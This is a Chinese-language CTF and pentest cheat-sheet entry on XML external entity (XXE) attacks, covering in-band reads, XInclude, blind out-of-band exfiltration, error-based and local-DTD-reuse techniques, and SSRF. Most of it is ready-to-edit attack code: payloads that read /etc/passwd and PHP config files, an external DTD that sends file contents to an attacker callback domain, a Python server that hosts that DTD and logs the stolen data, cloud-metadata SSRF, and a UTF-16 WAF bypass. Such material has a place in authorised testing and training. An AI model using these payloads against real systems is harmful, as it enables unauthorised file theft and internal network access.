---
id: xxe-oob-exfil-and-error-based
title: "XXE：有回显、Blind OOB 与本地 DTD 复用报错"
category: 01-Web
subcategory: xxe
granularity: payload
summary: "XXE 有回显、盲 OOB、外部 DTD 报错与本地 DTD 复用 Payload"
prerequisites:
  - "XML 解析器允许 external general/parameter entities 或外部 DTD；或存在可用的 XInclude/php://filter 替代路径"
  - "盲 OOB 需要解析进程可出网（HTTP/DNS/FTP）；错误型需要解析错误文本返回客户端"
  - "本地 DTD 复用需要目标 OS/发行版/组件中存在可预测 DTD 路径和可重定义实体；需先用路径探测确认"
reliability: medium
tags: [xxe, xml-external-entity, xxe-oob, blind-xxe, error-based-xxe, external-dtd, local-dtd, xinclude, php-filter, libxml2, jaxp, exfil]
sources:
  - "D:/MyMarkdown/CTF-Resources/PayloadsAllTheThings/XXE Injection/README.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/pentesting-web/xxe-xee-xml-external-entity.md"
  - "D:/Workspace/ctf/ctf-skills/ctf-web/server-side-2.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

先在可控 XML 节点内放置一个内部实体（`<!DOCTYPE foo [<!ENTITY t "CANARY">]><foo>&t;</foo>`）确认解析器是否做实体展开，再区分 general entity（`&name;`，可用于文档内容）与 parameter entity（`%name;`，只能位于 DTD 内）。

| 类型 | 关键 Payload 形态 | 必要前提 | 可观察结果 |
|---|---|---|---|
| 有回显 | `<!ENTITY xxe SYSTEM "file:///etc/passwd">`，节点内用 `&xxe;` | 外部 general entity 开启；DTD 可进入解析器；节点内容回显 | 文件内容直接出现在响应 |
| PHP 包装器 | `SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd"` | PHP 且对应 stream wrapper 可用；外部实体可加载 | Base64 文本，适合二进制/多行文件 |
| XInclude | `<xi:include parse="text" href="file:///etc/passwd"/>` | 解析器支持 XInclude；可在文档节点内注入，不能控制 DOCTYPE 也可 | 节点处插入文件文本 |
| 盲 OOB | 主文档引用外部 DTD，DTD 中用 `%file;` 构造外带 URL | 外部 parameter entity 开启；解析进程能出网 | HTTP/DNS/FTP 回调携带数据 |
| 外部 DTD 报错 | DTD 中让不存在路径包含 `%file;` 内容 | 错误文本回显；允许外部 DTD 的嵌套声明 | 错误消息中带出文件内容 |
| 本地 DTD 复用 | 重定义系统本地 DTD 里的参数实体，再嵌套报错 | 出网被禁；本地 DTD 路径与实体名精确匹配；错误回显 | 错误路径含 `%file;` 内容 |
| XXE-SSRF | `<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">` | 外部实体展开且解析进程可访问内网 | 响应中带出内网/元数据；或 OOB 回调 |

解析器差异必须实测：PHP DOMDocument/SimpleXML 通常需要在加载时显式启用 `LIBXML_NOENT`（实体替换）与 `LIBXML_DTDLOAD`（外部 DTD）；Java JAXP 受 `external-general-entities`、`external-parameter-entities`、`load-external-dtd` 与 `FEATURE_SECURE_PROCESSING` 影响；框架/网关还可能在进入解析器前剥离 `DOCTYPE` 或直接拒绝 4xx。默认配置、libxml/JAXP 版本不同，不能仅靠“已知支持 XXE”推断可用。

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

- 有回显 XXE 只需一个从文档节点可达的外部 general entity；没有回显但能取外部 DTD 时，参数实体可以把“读文件”和“发请求”拆成两阶段。参数实体不能写在普通节点中，也不能在内部 DTD 的实体值里直接再嵌套参数实体引用；OOB/报错 DTD 通常要放在攻击者控制的外部 DTD 中。
- 外部 DTD 中嵌套声明要用字符引用保护 `%`（如 `&#x25;`），否则解析器会把它当普通字符或错误展开。最典型的报错 DTD 是：先定义 `%file` 读文件，再定义 `%eval` 动态声明 `%error`，让 `file:///nonexistent/%file;` 触发错误，最后依次引用 `%eval;`、`%error;`。
- HTTP OOB 外带受 URL 字符集、换行与长度限制：`/etc/passwd` 这类多行文件直接拼到 URL 常只得到第一行或解析失败。优先用 PHP `php://filter/convert.base64-encode/resource=...` 得到单行；非 PHP 时用单行文件如 `/etc/hostname`、FTP 外带或错误型带出。
- 外部 DTD 报错要求错误文本回流到客户端；如果应用只给统一 500/空页，改用 OOB。内部 DTD 通常不允许“实体声明里再声明参数实体”，所以 `file:///nonexistent/%file;` 这类嵌套 declare 一般要放到外部 DTD，或借助本地 DTD 的既有参数实体重定义。
- 本地 DTD 复用是在不能出网时把外部读取与报错“落地”到已安装文件：先加载目标系统里的已知 DTD，再在内部子集中重定义它会用到的参数实体名。`/usr/share/yelp/dtd/docbookx.dtd` 的 `ISOamso`、`/usr/share/xml/fontconfig/fonts.dtd` 的 `constant`、Windows `C:\Windows\System32\wbem\xml\cim20.dtd` 的 `SuperClass` 是常见示例；路径、文件是否存在及实体名要按目标系统核对，不能跨发行版盲目套用。
- `XInclude` 不是 `DOCTYPE` 的等价替代，只在解析器启用 XInclude 且攻击者能向文档内部插入元素时有效；它不通过实体替换，因此对“禁 DTD 但仍解析 XInclude”的栈有价值。`SYSTEM` 与 `PUBLIC` 在外部资源定位上近似，可按 WAF 规则尝试变体。
- 编码绕过只改变 XML 传输表示，不改变解析语义：转成 UTF-16BE/LE 并正确设置 BOM/`Content-Type` 可绕开只看 UTF-8 字符串的 WAF，但目标 XML 解析器必须接受该字节序和声明；先发无害文档确认 Content-Type 处理，不要只做文本替换。
- 外部实体加载还可能引发 SSRF（`http://127.0.0.1:2379/...`）、SMB NTLM 泄漏（Windows `file://///attacker/share`）或拒绝服务（实体扩展）；这些是不同原语，需要分别验证响应/回调，不要从“有回显”推断所有文件都读得到。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>
```

```xml
<?xml version="1.0"?>
<!-- PHP 二进制/多行文件走 Base64；把 /var/www/html/config.php 换成目标路径 -->
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/config.php">]>
<foo>&xxe;</foo>
```

```xml
<!-- 无法控制 DOCTYPE，但可插入子节点时 -->
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```

```xml
<?xml version="1.0"?>
<!-- 主文档：只负责加载外部 DTD；OAST_DOMAIN 换成回调域名 -->
<!DOCTYPE foo [<!ENTITY % ext SYSTEM "http://OAST_DOMAIN/evil.dtd">%ext;]>
<foo/>
```

```xml
<!-- 服务器上的 evil.dtd：单行文件可用 /etc/hostname；多行/二进制改用 php://filter -->
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://OAST_DOMAIN/?d=%file;'>">
%eval;
%exfil;
```

```xml
<!-- 外部 DTD 报错：客户端需显示解析错误；/etc/passwd 换为目标可读文件 -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

```python
# 本地 OOB 接收器：/evil.dtd 提供外部 DTD，其余请求打印外带 path
from http.server import BaseHTTPRequestHandler, HTTPServer
DTD = b"""<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://OAST_DOMAIN/?d=%file;'>">
%eval;
%exfil;"""
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        print("GET", self.path, flush=True)
        body = DTD if self.path.startswith("/evil.dtd") else b"ok"
        self.send_response(200)
        self.send_header("Content-Type", "application/xml-dtd" if self.path.startswith("/evil.dtd") else "text/plain")
        self.end_headers()
        self.wfile.write(body)
HTTPServer(("0.0.0.0", 8000), H).serve_forever()
```

```xml
<?xml version="1.0"?>
<!-- Linux 本地 DTD 复用：先确认 /usr/share/yelp/dtd/docbookx.dtd 存在且存在 ISOamso -->
<!DOCTYPE foo [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
  <!ENTITY % ISOamso '
    <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
    &#x25;eval;
    &#x25;error;
  '>
  %local_dtd;
]>
<foo/>
```

```bash
# 发送 XML；Content-Type 要匹配实际入口，UTF-16 绕过时同步改 charset 与 BOM
curl -sS -X POST 'http://TARGET/xml' -H 'Content-Type: application/xml' --data-binary @payload.xml
iconv -f UTF-8 -t UTF-16BE payload.xml > payload-utf16.xml
```

本地 DTD 先做存在性探测（会报 DTD 解析错误说明能加载该路径，找不到文件则给不同的错误）：

```xml
<!DOCTYPE foo [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
  %local_dtd;
]>
<foo/>
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 翻车现象 | 根因 | 直接修法 |
|---|---|---|
| 内部实体能展开，但 `file://`/`http://` 没反应或报 DTD 错误 | 外部实体或外部 DTD 加载被关闭（如 PHP `LIBXML_NOENT`/`LIBXML_DTDLOAD` 未设，Java 对应 feature 被禁） | 先确认解析器选项；尝试 XInclude、PHP 包装器或换入口；若 DOCTYPE 被剥离，转向 XInclude/XML 节点注入 |
| 主文档取回外部 DTD，但回调里没有文件内容 | URL 中的换行导致请求失败；`%file;` 内容没有成功注入嵌套实体；外部 DTD 未正确缓存/Content-Type 不对 | 用 `/etc/hostname` 验证链路；PHP 改 `php://filter/convert.base64-encode`；检查 DTD 中 `&#x25;` 转义和 `%eval; %exfil;` 顺序 |
| 报错型没有返回文件内容 | 应用不显示解析错误；嵌套声明放在内部 DTD 未被允许；目标文件不可读 | 改外部 DTD；让错误 DTD 由 OAST 提供；同时检查响应日志/调试接口和文件权限 |
| 本地 DTD 复用无效 | DTD 路径不存在、目标发行版无该包、实体名随版本变化，或解析器禁外部 DTD | 先用 `SYSTEM "file:///path"` 探针确认可加载与错误差异；按目标 OS/组件版本匹配 DTD/实体名，必要时用攻击者机器上的同版本镜像 |
| OOB 回调被 WAF/出网策略拦截 | 解析进程无外网、只允许 DNS、代理阻断 HTTP，或 WAF 拦截 URL 中的百分号编码数据 | 先做 DNS-only 回调确认；改用 FTP/本地 DTD/错误型；检查 WAF 是否只检查 Content-Type 或 UTF-8 文本 |
